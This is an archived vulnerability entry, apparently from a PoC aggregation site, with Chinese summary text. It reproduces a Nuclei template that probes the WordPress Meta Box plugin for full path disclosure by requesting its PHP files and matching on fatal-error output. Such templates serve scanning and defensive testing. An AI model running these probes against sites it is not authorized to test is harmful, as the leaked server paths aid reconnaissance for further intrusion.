---
title: 'wordpress-meta-box-fpd: WordPress Meta Box - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Meta Box
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-meta-box-fpd.yaml
biupoc_url: https://poc.biu.life/ti/j5wucmfqXKzOonR130aO8i4ilZIFO9SAH9Kha1-3y98TegMuuiwFZvqwpge0XVLLdPE6zhxN8MNNdyveqsc_xcYXFXiWdKBXcHCppPdyPg3gxHI7
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-meta-box-full-path-disclosure_28539
- https://s4e.io/tools/wordpress-meta-box-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-meta-box-fpd.yaml
- https://cve.imfht.com/poc_detail/4b4ed4149486f4af71a0ca7d1e5289f05f91b71a?lang=en
---

# wordpress-meta-box-fpd: WordPress Meta Box - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j5wucmfqXKzOonR130aO8i4ilZIFO9SAH9Kha1-3y98TegMuuiwFZvqwpge0XVLLdPE6zhxN8MNNdyveqsc_xcYXFXiWdKBXcHCppPdyPg3gxHI7) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Meta Box
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The Meta Box – WordPress Custom Fields Framework plugin for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path.

## PoC

```yaml
id: wordpress-meta-box-fpd

info:
  name: WordPress Meta Box - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    The Meta Box – WordPress Custom Fields Framework plugin for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path.
  reference:
    - https://wordpress.org/plugins/meta-box/
  metadata:
    publicwww-query: "/wp-content/plugins/meta-box/"
  tags: wordpress,wp-plugin,fpd,disclosure,meta-box,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/meta-box/meta-box.php"
      - "{{BaseURL}}/wp-content/plugins/meta-box/inc/loader.php"
      - "{{BaseURL}}/wp-content/plugins/meta-box/inc/core.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "wp-content/plugins/meta-box")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4b0a00483046022100b5ae3444826f9d01fe0dc215b8eef138112985ff434db23a5cc80bfd464a92bd022100850a1340540ffe3e548700291d663a1c1af4260463cdf2cb15674b3d89071c3f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-meta-box-fpd-wordpress-meta-box-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-meta-box-fpd-wordpress-meta-box-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-meta-box-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-meta-box-full-path-disclosure_28539
- https://s4e.io/tools/wordpress-meta-box-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-meta-box-fpd.yaml
- https://cve.imfht.com/poc_detail/4b4ed4149486f4af71a0ca7d1e5289f05f91b71a?lang=en
